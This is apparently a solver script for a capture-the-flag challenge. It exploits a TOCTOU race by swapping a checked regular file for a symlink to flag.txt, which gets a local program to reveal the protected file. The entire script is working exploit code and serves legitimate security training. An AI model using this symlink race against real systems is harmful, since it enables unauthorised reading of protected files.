"""21 TOCTOU race: give the program a regular file, wait until it has checked it, then replace the path with
a symlink to flag.txt before it opens it."""
import os
from pathlib import Path
from common import chall, step, show, done, find_flag
from pwn import process

_, path, cwd = chall("21")
work = Path(cwd) / "work"
work.mkdir(exist_ok=True)
link = work / "note.txt"
if link.is_symlink() or link.exists():
    link.unlink()
link.write_text("harmless\n")
step("Direct request for the flag is denied")
p = process([path, "flag.txt"], cwd=cwd); show("flag.txt", p.recvall(timeout=2).strip())
step("Start with a regular file; after 'checked', swap it for a symlink to ../flag.txt")
p = process([path, "work/note.txt"], cwd=cwd)
show("program", p.recvline().strip())
link.unlink()
os.symlink("../flag.txt", link)
out = p.recvall(timeout=3)
show("output", out)
done(find_flag(out))
